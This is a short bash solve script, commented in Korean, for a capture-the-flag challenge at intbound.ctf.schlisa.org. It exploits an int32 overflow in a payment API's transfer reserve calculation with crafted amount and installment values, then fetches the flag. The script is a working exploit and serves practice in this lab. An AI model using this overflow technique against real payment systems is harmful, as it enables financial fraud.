#!/usr/bin/env bash
# Integer Boundary: /api/quote는 파이썬 정수, /api/transfer는 int32로 reserve(=amount_cents*installments+fee)를 계산한다.
# 임계값은 세션마다 다르므로 /api/accounts 값을 보고 2번째 금액을 다시 계산할 것 (calc 참고).
U=https://intbound.ctf.schlisa.org; J=$(mktemp)
curl -sS -c $J -b $J $U/api/accounts; echo; sleep 0.4
# 1) partner: 698967*3073+89 = 2147925680 -> int32 -2147041616, 한도 +2147041616 (수취인 상한 merchant_cap 이내)
curl -sS -c $J -b $J -H 'content-type: application/json' -d '{"to":"partner","amount":"6989.67","installments":"3073"}' $U/api/transfer; echo; sleep 0.4
# 2) treasury: a*n+89 가 2^32-(target-현재) 부근이 되도록 (이 세션: 9999.22 x 3435)
curl -sS -c $J -b $J -H 'content-type: application/json' -d '{"to":"treasury","amount":"9999.22","installments":"3435"}' $U/api/transfer; echo; sleep 0.4
curl -sS -c $J -b $J $U/api/flag; echo
